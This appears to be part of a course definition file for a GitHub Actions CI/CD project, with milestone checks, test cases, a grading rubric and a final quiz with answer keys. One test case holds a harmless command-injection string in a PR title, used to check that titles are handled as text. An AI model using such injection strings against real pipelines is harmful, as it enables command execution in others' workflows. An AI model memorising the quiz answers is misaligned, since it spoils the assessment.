        description: "Add permissions blocks to every workflow, lock actions or pin them to SHAs, add Dependabot configuration, and add a PR-title check that reads the title through env.",
        checks: [
          "With SHA pinning, searching the workflows for `@v` followed by a digit finds nothing, because each third-party `uses` line has a 40-character SHA and a version comment; with a lockfile, `actions.lock` is committed and lists every workflow that uses an action",
          "Every workflow file contains a permissions block",
          "A PR titled with quotes and semicolons is checked as text and does not execute anything",
          "Dependabot's page shows both ecosystems configured without errors",
        ],
      },
      {
        id: "image-and-release",
        title: "Container image and release",
        description: "Add the image workflow with metadata tags and the release workflow, then push a v0.1.0 tag and a v0.2.0-rc.1 tag.",
        checks: [
          "The PR run builds the image but the log shows no push",
          "After tagging v0.1.0, GHCR shows 0.1.0, 0.1 and sha- tags pointing to one digest (and latest, unless you set `flavor: latest=false`)",
          "The v0.2.0-rc.1 release is marked as a pre-release and 0.2 is not tagged",
          "Release notes list the merged pull requests",
        ],
      },
      {
        id: "staged-deploy",
        title: "Staged deployment with approval",
        description: "Create the environments with protection rules and environment secrets, then add deploy-staging, smoke-test and deploy-production jobs using a simulated deploy script.",
        checks: [
          "A tagged release deploys to staging, runs the smoke test and pauses with Waiting for review",
          "Approving releases production; the deployment records or job summaries for both environments show the same digest",
          "A workflow run from a feature branch cannot deploy to production",
          "Breaking the smoke test URL stops the pipeline before production",
        ],
      },
      {
        id: "runbook",
        title: "Runbook and portfolio polish",
        description: "Write docs/RUNBOOK.md and a README section with a pipeline diagram, badges and links to example runs.",
        checks: [
          "The runbook's rollback steps work when followed literally to redeploy the previous digest",
          "The README links to a green run, a red run you fixed, and a production approval",
          "A reviewer unfamiliar with the project can explain what happens on PR, merge and tag from the README alone",
        ],
      },
    ],
    testCases: [
      {
        name: "Failing test blocks merge",
        steps: "Open a PR that breaks one unit test on one runtime version only.",
        expected: "The matching matrix job fails, the other completes because fail-fast is false, ci-passed does not succeed, and the merge button stays disabled.",
      },
      {
        name: "Script injection attempt is inert",
        steps: "Open a PR titled `fix\"; echo INJECTED; echo \"` and read the title-check job log.",
        expected: "The title is printed or rejected as text; no line reading INJECTED appears as a separate command output.",
      },
      {
        name: "Fork-style safety",
        steps: "Trigger the image workflow from a pull request.",
        expected: "The image builds, the GHCR login is skipped, and nothing is pushed.",
      },
      {
        name: "Approval gate",
        steps: "Push tag v0.3.0 and wait for the pipeline.",
        expected: "Staging deploys automatically; production waits for a required reviewer and deploys the same digest only after approval.",
      },
      {
        name: "Rollback drill",
        steps: "Follow RUNBOOK.md to roll production back to the previous release's digest.",
        expected: "Production's latest deployment record shows the previous digest, deployed through the environment with approval, without rebuilding.",
      },
    ],
    rubric: [
      {
        criterion: "CI design and feedback speed",
        levels: {
          excellent: "Fast checks report first, the matrix covers realistic versions, installs are reproducible and cached, and one stable summary check gates merges.",
          proficient: "CI runs lint and a matrix on every PR with lockfile installs; gating works but naming or ordering could be cleaner.",
          developing: "CI runs on PRs but without a matrix, lockfile installs or a reliable required check.",
        },
      },
      {
        criterion: "Security hardening",
        levels: {
          excellent: "Least-privilege permissions everywhere, locked or SHA-pinned actions kept current by Dependabot, environment-scoped secrets and no untrusted interpolation.",
          proficient: "Permissions and pinning are present with minor gaps, such as one broad scope or one action left on an unlocked tag.",
          developing: "Default permissions, unlocked tag or branch references, or untrusted values in run scripts remain.",
        },
      },
      {
        criterion: "Delivery and deployment",
        levels: {
          excellent: "One image is built, tagged from Git context, recorded by digest and promoted through staging and approved production; releases are automatic and correct for pre-releases.",
          proficient: "Image, release and staged deploy work, but the digest is not consistently used or pre-releases are mishandled.",
          developing: "Images are rebuilt per environment, pushed from PRs, or deployments lack an approval gate.",
        },
      },
      {
        criterion: "Operability and documentation",
        levels: {
          excellent: "The runbook is accurate, tested by a rollback drill, and the README lets a stranger understand and verify the pipeline from linked runs.",
          proficient: "The runbook covers the required topics, with some steps that need interpretation.",
          developing: "Documentation is missing, untested, or does not match how the pipeline behaves.",
        },
      },
    ],
    estimatedMinutes: 900,
    stretch: [
      "Add an integration test job using a Postgres service container with health checks",
      "Move the CI jobs into a reusable workflow and call it from two repositories",
      "Add artifact attestations for the image and verify them before deploying",
      "Replace the simulated deploy with OIDC-based authentication to a cloud sandbox account you control, with a trust policy restricted to the production environment",
      "Add a scheduled weekly workflow that tests against the newest runtime version with continue-on-error",
    ],
  },
  final: {
    passMark: 0.7,
    questions: [
      {
        type: "scenario",
        scenario: "Every merge to main is built, tested and deployed to production automatically within minutes. There is no approval step.",
        prompt: "Which practice is this?",
        options: [
          "Continuous integration without delivery",
          "Continuous deployment of every change",
          "Continuous delivery with a manual gate",
          "Trunk-based development without CI",
        ],
        answer: 1,
        feedback: [
          "Releases happen automatically here, which goes beyond integration.",
          "Correct. Every passing change reaches production with no human step.",
          "There is no manual gate in this process.",
          "Every merge is built and tested, so CI is clearly present.",
        ],
        explain: "Continuous deployment releases every passing change automatically.",
      },
      {
        type: "single",
        prompt: "A required check named `test` blocks every PR after a refactor of ci.yml, even though all jobs are green. What most likely changed?",
        options: [
          "The job was renamed, so no job reports a check called test",
          "The workflow gained a matrix, which disables required checks",
          "A required review was dismissed when the refactor was pushed",
          "The repository's default branch was renamed to trunk",
        ],
        answer: 0,
        feedback: [
          "Correct. Required checks match by name; the old name never reports.",
          "Matrices create checks named with their values; they do not disable requirements.",
          "A dismissed review shows as a missing approval, not as a waiting check called test.",
          "Branch renames move protection with the branch; the symptom points to a missing check name.",
        ],
        explain: "Keep required check names stable, or update branch rules when you rename jobs.",
      },
      {
        type: "scenario",
        scenario: "`on: push: branches: [main]` and `paths: ['app/**']`. A developer pushes to `main` a commit changing only `app/README.md` and `.github/workflows/ci.yml`.",
        prompt: "Does the workflow run?",
        options: [
          "No, because workflow file changes never trigger their own workflow",
          "Yes, because app/README.md matches app/** and the branch matches",
          "No, because README files are excluded from path filters by default",
          "Yes, but only because the workflow file itself was modified",
        ],
        answer: 1,
        feedback: [
          "Changing the workflow file is an ordinary change; it matters only if a path filter includes it, and here none does.",
          "Correct. One included file and a matching branch are enough.",
          "No files are excluded by default; only your patterns decide.",
          "The workflow file does not match app/**, so it is not the reason.",
        ],
        explain: "With branches and paths, both must be satisfied; one included file satisfies the path filter.",
      },
      {
        type: "multi",
        prompt: "Which statements about dependency caching with actions/cache are true? Select all that apply.",
        options: [
          "cache-hit is true only when the exact key matched",
          "restore-keys are matched as prefixes, newest cache first",
          "An existing cache key is overwritten at the end of each job",
          "A feature branch can restore caches from the default branch",
          "Caches saved by one pull request are visible to others",
        ],
        answers: [0, 1, 3],
        feedback: [
          "Correct. Prefix restores report false.",
          "Correct. The most recently created match for a prefix wins.",
          "Caches are immutable; a new key is needed for new content.",
          "Correct. The default branch's caches are shared with other branches.",
          "A cache saved by a pull request run is limited to that pull request, so others cannot restore it.",
        ],
        explain: "Exact keys hit, restore keys give older head starts, and keys must change when content changes.",
      },
      {
        type: "single",
        prompt: "Matrix `python: ['3.12', '3.13']`, `os: [ubuntu-latest, windows-latest]`, with `exclude: - os: windows-latest`. How many jobs run?",
        options: [
          "4, because exclude only affects jobs that fail",
          "2: the Ubuntu jobs for both Python versions only",
          "3, because exclude removes a single combination",
          "1, because exclude also removes the second Python",
        ],
        answer: 1,
        feedback: [
          "exclude removes combinations before anything runs, regardless of outcome.",
          "Correct. An exclude entry with only os matches both Windows combinations.",
          "An entry removes every combination that matches all of its keys; here that is two.",
          "The Python values are untouched; only Windows combinations go.",
        ],
        explain: "exclude entries can be partial; every combination matching all their keys is removed.",
      },
      {
        type: "debug",
        prompt: "The deploy job should run only after build succeeds, and only for pushes to main. Click the faulty line.",
        language: "text",
        code: "deploy:\n  needs: build\n  if: always() && github.ref == 'refs/heads/main'\n  runs-on: ubuntu-latest\n  environment: production\n  steps:\n    - run: ./deploy.sh",
        answerLine: 3,
        fix: "  if: github.ref == 'refs/heads/main'",
        explain: "always() overrides the implicit success() check, so the deploy would run even when build failed.",
      },
      {
        type: "scenario",
        scenario: "A team copies the same setup steps (install runtime, restore cache, install dependencies) into eight jobs across three workflows in one repository.",
        prompt: "What is the cleanest way to remove the duplication?",
        options: [
          "A reusable workflow, because it can be shared across repositories",
          "A local composite action used as a step in every job",
          "A matrix that lists the setup steps as matrix values",
          "An environment that stores the setup steps as variables",
        ],
        answer: 1,
        feedback: [
          "Reusable workflows replace whole jobs, so the eight jobs' own steps would no longer share a workspace with the setup.",
          "Correct. A composite action runs the shared steps inside each job.",
          "Matrix values are data, not steps.",
          "Environments hold secrets, variables and protection rules, not steps.",
        ],
        explain: "Share steps with composite actions and whole jobs with reusable workflows.",
      },
      {
        type: "order",
        prompt: "Order these concurrency events for a deploy job with `cancel-in-progress: false`, when runs A, B and C arrive while A is deploying.",
        items: ["A starts deploying", "B arrives and waits as pending", "C arrives; B is cancelled and C becomes pending", "A finishes and C starts deploying"],
        explain: "A group holds one running and one pending member; the newest pending run replaces older ones.",
      },
      {
        type: "single",
        prompt: "A workflow sets `permissions: contents: read` at the top. A job sets `permissions: issues: write`. What can that job's token do with repository contents?",
        options: [
          "Read them, because workflow and job permissions are merged",
          "Nothing: the job block replaces the workflow one",
          "Write them, because any write scope upgrades contents too",
          "Read them, because contents: read is always implied",
        ],
        answer: 1,
        feedback: [
          "They are not merged; the job block replaces the workflow block.",
          "Correct. In the job's block, contents is unlisted and therefore none.",
          "Scopes are independent; issues: write grants nothing on contents.",
          "Only metadata read access is always present, not contents.",
        ],
        explain: "Repeat contents: read in job-level blocks that need checkout.",
      },
      {
        type: "code",
        prompt: "Complete the step so the issue title is handled safely.",
        language: "text",
        code: "- env:\n    ISSUE_TITLE: ${{ github.event.issue.title }}\n  run: echo \"Triage - ____\"",
        accept: ["$ISSUE_TITLE", "${ISSUE_TITLE}"],
        explain: "Expand the environment variable inside double quotes; never put the expression in the script.",
      },
      {
        type: "scenario",
        scenario: "A widely used action you reference as `@v4` is compromised, and its v4 tag is moved to a malicious commit.",
        prompt: "Which configuration would have kept your workflows on the safe code?",
        options: [
          "Referencing the action as @v4.2 instead of @v4",
          "Pinning to a reviewed release's full commit SHA",
          "Setting the job's timeout-minutes to a low value",
          "Storing the action's name in a repository variable",
        ],
        answer: 1,
        feedback: [
          "A more specific tag is still a tag, and tags can be moved too.",
          "Correct. A commit SHA cannot be changed to point at different code.",
          "A short timeout does not stop malicious code from running.",
          "Indirection through a variable does not make the reference immutable.",
        ],
        explain: "A tag can be moved. A full commit SHA, written in the uses line or recorded in a workflow lockfile, cannot.",
      },
      {
        type: "single",
        prompt: "What does `permissions: packages: write` allow in an image-publishing job?",
        options: [
          "Creating GitHub releases for version tags",
          "Pushing images to GHCR with the GITHUB_TOKEN",
          "Reading secrets stored in the production environment",
          "Approving deployments to protected environments",
        ],
        answer: 1,
        feedback: [
          "Releases need contents: write.",
          "Correct. It lets the job's token publish packages, including container images.",
          "Permissions control the token, not access to secrets.",
          "Approvals are made by people listed as required reviewers.",
        ],
        explain: "Grant packages: write only to the job that pushes images.",
      },
      {
        type: "scenario",
        scenario: "Production runs 4.0.1, which is failing. 4.0.0 is recorded by digest in the deployment record and its image is still in the registry.",
        prompt: "What should the on-call engineer do first?",
        options: [
          "Rebuild v4.0.0 from its tag and deploy the fresh image",
          "Redeploy the recorded 4.0.0 digest via the environment",
          "Delete the 4.0.1 image so production pulls an older one",
          "Disable the production environment's protection rules",
        ],
        answer: 1,
        feedback: [
          "A rebuild may differ from the image that actually ran well.",
          "Correct. Redeploy the exact artifact that is known to work, through the normal gate.",
          "Deleting an image does not change running containers.",
          "Protection rules are part of a safe rollback, not an obstacle to remove.",
        ],
        explain: "Roll back to a recorded, previously tested artifact.",
      },
      {
        type: "multi",
        prompt: "A test passes locally but fails on a GitHub-hosted Linux runner. Which are plausible causes? Select all that apply.",
        options: [
          "A file name differs only in letter case from an import",
          "The test formats today's date without a time zone",
          "The runner uses a different runtime version because none is pinned",
          "npm ci installed newer versions than the lockfile lists",
          "Files left on the runner by the previous job interfere",
        ],
        answers: [0, 1, 2],
        feedback: [
          "Correct. Linux file systems are case-sensitive.",
          "Correct. Runners use UTC.",
          "Correct. Unpinned runtimes drift.",
          "npm ci installs exactly the locked versions, or fails if the lockfile and package.json disagree.",
          "Each GitHub-hosted job starts on a fresh virtual machine. Leftover files are a self-hosted runner problem.",
        ],
        explain: "Case sensitivity, time zones and unpinned versions are the usual works-on-my-machine causes.",
      },
      {
        type: "short",
        prompt: "Describe, in order, the first three things you would do after finding a production deploy token printed in a public workflow log.",
        modelAnswer: "First revoke or rotate the token at the service that issued it, because anyone could have copied it. Second, check that service's logs for any use of the token during the exposure window. Third, replace it with a new credential stored as an environment secret (or move to OIDC), remove or restrict the log, and fix whatever printed it, for example by passing secrets via env and masking generated values.",
        keyPoints: ["Revoke or rotate immediately", "Investigate possible misuse", "Replace properly and fix the cause of the leak"],
      },
    ],
  },
};
